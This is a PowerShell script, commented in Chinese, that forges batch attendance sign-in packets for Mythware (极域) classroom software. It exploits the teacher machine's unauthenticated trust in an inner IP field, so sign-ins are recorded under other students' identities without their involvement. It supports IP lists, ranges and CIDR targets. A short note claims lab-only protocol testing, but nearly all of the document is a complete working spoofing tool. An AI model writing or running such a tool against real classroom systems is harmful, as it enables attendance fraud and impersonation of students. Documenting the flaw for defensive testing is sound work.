<#
.SYNOPSIS
    极域(Mythware) 签到请求批量发送器（含内层 IP 伪造）

.DESCRIPTION
    教师端判定「这是谁签的到」时，**只看报文 payload 里的 4 字节内层 IP**，
    既不校验 UDP 源地址，也不校验源端口。所以只要把内层 IP 填成另一台学生机的
    IP，教师端就会把这笔记成那个学生的签到，并自动补上那台机器的计算机名 ——
    被冒名的那台机器自身不需要运行任何程序，也不需要配合。

    本脚本就是把这个特性做成可批量执行的形式：对一组目标是、逐个构造 450 字节的
    `DMOC cmd=0x1B sub=6` 报文并发送。

    **硬限制（2026-12-06 实测）**：内层 IP 必须出现在教师端「在线学生表」里。
    不在表里的 IP（如 192.168.100.222）教师端会**直接丢弃**，列表里连空行都不会出现。

.PARAMETER Teacher
    教师机 IP，报文发往它的 UDP/4705。

.PARAMETER Ip
    内层 IP 列表，可写多个：-Ip 192.168.100.165,192.168.100.198
    逗号前后可以有空格；空元素（连写两个逗号）会被跳过。
    本参数同时兼容「-File 调用时整串只算一个元素」的情形：脚本内部会再按逗号拆一次。

.PARAMETER IpRange
    内层 IP 范围。支持三种写法：
      192.168.100.150-160      最后一个八位组范围
      192.168.100.150-101.20   跨网段范围（100.150 ~ 101.20）
      192.168.100.0/24         CIDR（网络号与广播地址自动排除）

.PARAMETER IpFile
    目标清单文件，每行一个目标，支持 `ip` 或 `ip,学号,姓名` 三列，# 开头为注释。
    给了学号/姓名时优先用文件里的，没给则用 -SidPrefix / -NamePrefix 自动生成。

.PARAMETER SidPrefix
    自动生成学号的前缀，默认 2025。

.PARAMETER SidStart
    自动生成学号的起始序号，默认 101。学号会是 SidPrefix + 三位序号。

.PARAMETER NamePrefix
    自动生成姓名的前缀，默认 BATCH。

.PARAMETER Repeat
    每个目标的报文重复发送份数，默认 4（与原程序一致）。

.PARAMETER DelayMs
    每个目标之间的间隔毫秒，默认 300。批量时要给教师端留出处理时间。

.PARAMETER DryRun
    只构造并统计报文，不发送。用来自检、或先看清将要发什么。

.PARAMETER SelfTest
    用固定 GUID / 固定内层 IP 构造一份报文，与 captures/fixture_signin_450.hex
    逐字节比对后退出。用来确认本脚本的组包逻辑与抓包原文一致。

.EXAMPLE
    # 自检：组包逻辑与抓包原文逐字节一致？
    .\signin_batch.ps1 -Teacher 192.168.100.108 -SelfTest

.EXAMPLE
    # 先看清楚要对哪 254 个 IP 发什么，不真的发
    .\signin_batch.ps1 -Teacher 192.168.100.108 -IpRange 192.168.100.0/24 -DryRun

.EXAMPLE
    # 真发：给两台在线学生机各签一次
    .\signin_batch.ps1 -Teacher 192.168.100.108 -Ip 192.168.100.165,192.168.100.198 -SidStart 201

.NOTES
    仅用于自有实验室环境的协议验证与压力测试。
    本特性说明教师端对签到没有任何身份认证 —— 这是被测系统的设计缺陷，
    请在授权范围内使用，不要用于伪造真实考勤。
#>
[CmdletBinding(DefaultParameterSetName = 'List')]
param(
    [Parameter(Mandatory = $true)][string]$Teacher,

    [Parameter(ParameterSetName = 'List')][string[]]$Ip,
    [Parameter(ParameterSetName = 'Range')][string]$IpRange,
    [Parameter(ParameterSetName = 'File')][string]$IpFile,

    [string]$SidPrefix = '2025',
    [int]$SidStart = 101,
    [string]$NamePrefix = 'BATCH',

    [int]$Repeat = 4,
    [int]$DelayMs = 300,

    [switch]$DryRun,
    [switch]$SelfTest,

    # 自检用：固定 GUID（32 位 hex）
    [string]$FixedGuid,
    # 自检用：固定内层 IP
    [string]$FixedIp,
    [string]$FixturePath
)

$ErrorActionPreference = 'Stop'

# ---------------------------------------------------------------- 常量
$MAGIC      = [byte[]](0x44, 0x4D, 0x4F, 0x43)   # 'DMOC'
$VERSION    = [BitConverter]::GetBytes([uint32]0x00010000)
$CONST_4E20 = [BitConverter]::GetBytes([uint32]0x00004E20)
$CLASS_CMD  = [BitConverter]::GetBytes([uint32]0x00000200)
$CMD_NAME   = [BitConverter]::GetBytes([uint32]0x0000001B)
$SUB_SIGNIN = [BitConverter]::GetBytes([uint32]6)
$PORT       = 4705

$SID_FIELD  = 128
$NAME_FIELD = 256

# ---------------------------------------------------------------- 组包
function ConvertTo-FixedUtf16([string]$text, [int]$fieldLen) {
    if ($null -eq $text) { $text = '' }
    $raw = [Text.Encoding]::Unicode.GetBytes($text)
    $maxBytes = $fieldLen - 2          # 留 1 个字符给 NUL 结尾
    if ($raw.Length -gt $maxBytes) { $raw = $raw[0..($maxBytes - 1)] }
    $buf = New-Object byte[] $fieldLen
    [Array]::Copy($raw, $buf, $raw.Length)
    return $buf
}

function New-SigninPacket {
    param(
        [byte[]]$InnerIp,
        [string]$StudentId,
        [string]$StudentName,
        [byte[]]$Guid
    )

    # payload（450 - 0x3C = 390 字节）= IP(4) + 学号[128] + 姓名[256] + tail(2)
    $bs = New-Object System.IO.MemoryStream
    $bs.Write($InnerIp, 0, 4)
    $f1 = ConvertTo-FixedUtf16 $StudentId  $SID_FIELD
    $bs.Write($f1, 0, $f1.Length)
    $f2 = ConvertTo-FixedUtf16 $StudentName $NAME_FIELD
    $bs.Write($f2, 0, $f2.Length)
    $bs.Write([byte[]]@(0x00, 0x70), 0, 2)
    $body = $bs.ToArray()

    $total = 0x3C + $body.Length
    if ($null -eq $Guid -or $Guid.Length -ne 16) {
        $Guid = New-Object byte[] 16
        $rng = [System.Security.Cryptography.RandomNumberGenerator]::Create()
        $rng.GetBytes($Guid); $rng.Dispose()
    }

    $ms = New-Object System.IO.MemoryStream
    $ms.Write($MAGIC, 0, 4)
    $ms.Write($VERSION, 0, 4)
    $ms.Write([BitConverter]::GetBytes([uint32]($total - 0x1C)), 0, 4)
    $ms.Write($Guid, 0, 16)
    $ms.Write($CONST_4E20, 0, 4)
    $ms.Write($InnerIp, 0, 4)
    $ms.Write([BitConverter]::GetBytes([uint32]($total - 0x29)), 0, 4)
    $ms.Write([BitConverter]::GetBytes([uint32]($total - 0x29)), 0, 4)
    $ms.Write($CLASS_CMD, 0, 4)
    $ms.Write([byte[]]::new(4), 0, 4)
    $ms.Write($CMD_NAME, 0, 4)
    $ms.Write($SUB_SIGNIN, 0, 4)
    $ms.Write($body, 0, $body.Length)

    [pscustomobject]@{ Bytes = $ms.ToArray(); Guid = $Guid }
}

function ConvertTo-IpBytes([string]$s) {
    $a = [System.Net.IPAddress]::Parse($s.Trim())
    if ($a.AddressFamily -ne [System.Net.Sockets.AddressFamily]::InterNetwork) {
        throw "只支持 IPv4：$s"
    }
    return $a.GetAddressBytes()
}

# ---------------------------------------------------------------- 目标展开
function Expand-IpSpec([string]$spec) {
    $spec = $spec.Trim()
    if ([string]::IsNullOrWhiteSpace($spec)) { return }

    # CIDR
    if ($spec -match '^(.+)/(\d{1,2})$') {
        $base = [System.Net.IPAddress]::Parse($Matches[1]).GetAddressBytes()
        $bits = [int]$Matches[2]
        if ($bits -lt 22) { throw "拒绝展开 /$bits（太大）；请用 -IpFile 精确列出目标" }
        $u = ([uint32]$base[0] -shl 24) -bor ([uint32]$base[1] -shl 16) -bor ([uint32]$base[2] -shl 8) -bor [uint32]$base[3]
        $mask   = if ($bits -eq 32) { [uint32]0 } else { [uint32]((0xFFFFFFFFL -shl (32 - $bits)) -band 0xFFFFFFFFL) }
        $net    = $u -band $mask
        $bcast  = $net -bor ((-bnot $mask) -band 0xFFFFFFFFL)
        for ($v = $net + 1; $v -lt $bcast; $v++) {
            '{0}.{1}.{2}.{3}' -f (($v -shr 24) -band 0xFF), (($v -shr 16) -band 0xFF), (($v -shr 8) -band 0xFF), ($v -band 0xFF)
        }
        return
    }

    # a.b.c.d-e  或  a.b.c.d-a.b.c.e
    if ($spec -match '^(\d+\.\d+\.\d+)\.(\d+)-(\d+\.\d+\.\d+\.\d+|\d+)$') {
        $pfx = $Matches[1]
        $start = [int]$Matches[2]
        $tail  = $Matches[3]
        $startU = ([uint32]$pfx.Split('.')[0] -shl 24) -bor ([uint32]$pfx.Split('.')[1] -shl 16) -bor ([uint32]$pfx.Split('.')[2] -shl 8) -bor [uint32]$start
        if ($tail -match '\.') {
            $t = [System.Net.IPAddress]::Parse($tail).GetAddressBytes()
            $endU = ([uint32]$t[0] -shl 24) -bor ([uint32]$t[1] -shl 16) -bor ([uint32]$t[2] -shl 8) -bor [uint32]$t[3]
        } else {
            $endU = ([uint32]$pfx.Split('.')[0] -shl 24) -bor ([uint32]$pfx.Split('.')[1] -shl 16) -bor ([uint32]$pfx.Split('.')[2] -shl 8) -bor [uint32]$tail
        }
        if ($endU -lt $startU) { throw "范围起点大于终点：$spec" }
        if (($endU - $startU) -gt 1024) { throw "范围过大（>1024）：$spec" }
        for ($v = $startU; $v -le $endU; $v++) {
            '{0}.{1}.{2}.{3}' -f (($v -shr 24) -band 0xFF), (($v -shr 16) -band 0xFF), (($v -shr 8) -band 0xFF), ($v -band 0xFF)
        }
        return
    }

    # 单个 IP
    [void](ConvertTo-IpBytes $spec)
    return $spec
}

function Get-Targets {
    $out = New-Object System.Collections.ArrayList

    if ($SelfTest) { return @() }

    if ($PSCmdlet.ParameterSetName -eq 'File') {
        $ridx = 0
        foreach ($line in Get-Content $IpFile) {
            $l = $line.Trim()
            if ($l -eq '' -or $l.StartsWith('#')) { continue }
            $p = $l -split ',\s*'
            if ($p.Count -ge 3) {
                [void]$out.Add([pscustomobject]@{ Ip = $p[0].Trim(); Sid = $p[1].Trim(); Name = $p[2].Trim() })
            } else {
                $ridx++
                [void]$out.Add([pscustomobject]@{
                    Ip   = $p[0].Trim()
                    Sid  = ('{0}{1:D3}' -f $SidPrefix, ($SidStart + $ridx - 1))
                    Name = ('{0}{1:D3}' -f $NamePrefix, ($SidStart + $ridx - 1))
                })
            }
        }
        return $out
    }

    $specs = @()
    if ($PSCmdlet.ParameterSetName -eq 'Range') {
        $specs = @(Expand-IpSpec $IpRange)
    } elseif ($Ip) {
        # -Ip 经 -File 传入时，整个 "a.b.c.d,a.b.c.e" 会作为**一个** string[] 元素进来，
        # 所以这里必须再按逗号拆一次；拆完逐个 Trim，空元素跳过。
        foreach ($one in $Ip) {
            foreach ($piece in ([string]$one -split ',')) {
                $spec = $piece.Trim()
                if ([string]::IsNullOrWhiteSpace($spec)) { continue }
                $specs += @(Expand-IpSpec $spec)
            }
        }
    } else {
        throw "必须给 -Ip / -IpRange / -IpFile 之一（或用 -SelfTest）"
    }

    $i = 0
    foreach ($s in $specs) {
        if ([string]::IsNullOrWhiteSpace($s)) { continue }
        [void]$out.Add([pscustomobject]@{
            Ip   = $s
            Sid  = ('{0}{1:D3}' -f $SidPrefix, ($SidStart + $i))
            Name = ('{0}{1:D3}' -f $NamePrefix, ($SidStart + $i))
        })
        $i++
    }
    return $out
}

# ---------------------------------------------------------------- 自检
if ($SelfTest) {
    if (-not $FixturePath) {
        $proj = Split-Path -Parent $PSScriptRoot
        $FixturePath = Join-Path $proj 'captures\fixture_signin_450.hex'
    }
    if (-not (Test-Path $FixturePath)) { throw "找不到 fixture：$FixturePath" }

    if (-not $FixedGuid) { $FixedGuid = '9836b94da978e3459c693d39a2edc7bc' }
    if (-not $FixedIp)   { $FixedIp   = '192.168.100.165' }

    $g = New-Object byte[] 16
    for ($i = 0; $i -lt 16; $i++) { $g[$i] = [Convert]::ToByte($FixedGuid.Substring($i * 2, 2), 16) }

    $pkt = New-SigninPacket -InnerIp (ConvertTo-IpBytes $FixedIp) -StudentId '2025001' -StudentName 'TESTUSER' -Guid $g
    $mine = (($pkt.Bytes | ForEach-Object { $_.ToString('x2') }) -join '').ToLower()
    $ref  = ((Get-Content $FixturePath -Raw).Trim()).ToLower()

    if ($mine -eq $ref) {
        Write-Host ("[ok] 自检通过：{0} 字节，与 fixture 逐字节一致" -f $pkt.Bytes.Length) -ForegroundColor Green
        exit 0
    }
    Write-Host ("[FAIL] 自检不一致：mine={0} 字节，ref={1} 字节" -f ($mine.Length / 2), ($ref.Length / 2)) -ForegroundColor Red
    for ($i = 0; $i -lt [Math]::Min($mine.Length, $ref.Length); $i += 2) {
        if ($mine.Substring($i, 2) -ne $ref.Substring($i, 2)) {
            Write-Host ("  首个差异在字节 0x{0:X} (offset {0})：mine={1} ref={2}" -f ($i / 2), $mine.Substring($i, 2), $ref.Substring($i, 2))
            break
        }
    }
    exit 1
}

# ---------------------------------------------------------------- 主流程
$targets = @(Get-Targets)
if ($targets.Count -eq 0) { throw "目标列表为空" }

Write-Host ("[info] 教师机 = {0}:{1}，目标 {2} 个，每目标 {3} 份" -f $Teacher, $PORT, $targets.Count, [Math]::Max(1, $Repeat))
Write-Host "[info] 注意：内层 IP 必须在教师端「在线学生表」里，否则教师端会静默丢弃"
Write-Host ""

$sep = '---'
$hdr = '{0,-3} {1,-16} {2,-10} {3,-14} {4,-6} {5}' -f '#', '内层 IP', '学号', '姓名', '字节', '结果'
Write-Host $hdr
Write-Host ($sep * 40)

if ($DryRun) {
    $i = 0
    foreach ($t in $targets) {
        $i++
        $pkt = New-SigninPacket -InnerIp (ConvertTo-IpBytes $t.Ip) -StudentId $t.Sid -StudentName $t.Name
        Write-Host ('{0,-3} {1,-16} {2,-10} {3,-14} {4,-6} {5}' -f $i, $t.Ip, $t.Sid, $t.Name, $pkt.Bytes.Length, 'dry-run')
    }
    Write-Host ""
    Write-Host ("[ok] 干跑完成：{0} 个报文已构造，未发送" -f $targets.Count) -ForegroundColor Green
    exit 0
}

$udp = New-Object System.Net.Sockets.UdpClient
$sent = 0; $failed = 0
try {
    $udp.Client.ReceiveTimeout = 600
    $ep = [System.Net.IPEndPoint]::new([System.Net.IPAddress]::Parse($Teacher), $PORT)
    $reps = [Math]::Max(1, $Repeat)

    $i = 0
    foreach ($t in $targets) {
        $i++
        try {
            $pkt = New-SigninPacket -InnerIp (ConvertTo-IpBytes $t.Ip) -StudentId $t.Sid -StudentName $t.Name
            for ($k = 0; $k -lt $reps; $k++) {
                [void]$udp.Send($pkt.Bytes, $pkt.Bytes.Length, $ep)
                if ($k -lt $reps - 1) { Start-Sleep -Milliseconds 40 }
            }
            $sent++
            Write-Host ('{0,-3} {1,-16} {2,-10} {3,-14} {4,-6} {5}' -f $i, $t.Ip, $t.Sid, $t.Name, $pkt.Bytes.Length, ("sent x{0}" -f $reps)) -ForegroundColor Green
        } catch {
            $failed++
            Write-Host ('{0,-3} {1,-16} {2,-10} {3,-14} {4,-6} {5}' -f $i, $t.Ip, $t.Sid, $t.Name, '-', ("FAIL: " + $_.Exception.Message)) -ForegroundColor Red
        }

        if ($i -lt $targets.Count -and $DelayMs -gt 0) { Start-Sleep -Milliseconds $DelayMs }

        # 顺手把教师回执读掉（回执按服务端策略发往 StudentMain 端口，这里通常读不到）
        while ($true) {
            try { [void]$udp.Receive([ref]([System.Net.IPEndPoint]::new([System.Net.IPAddress]::Any, 0))) }
            catch { break }
        }
    }
} finally { $udp.Close() }

Write-Host ""
Write-Host ("[done] 发送 {0} 个目标，失败 {1} 个" -f $sent, $failed) -ForegroundColor Green
Write-Host "[next] 判定结果只能看教师端：管理班级 → 签到信息，看列表是否新增对应行"
Write-Host "[note] 收不到回执是正常的（教师把回执发往 StudentMain 注册端口，不是本报文的源端口）"
exit $(if ($failed -gt 0) { 3 } else { 0 })
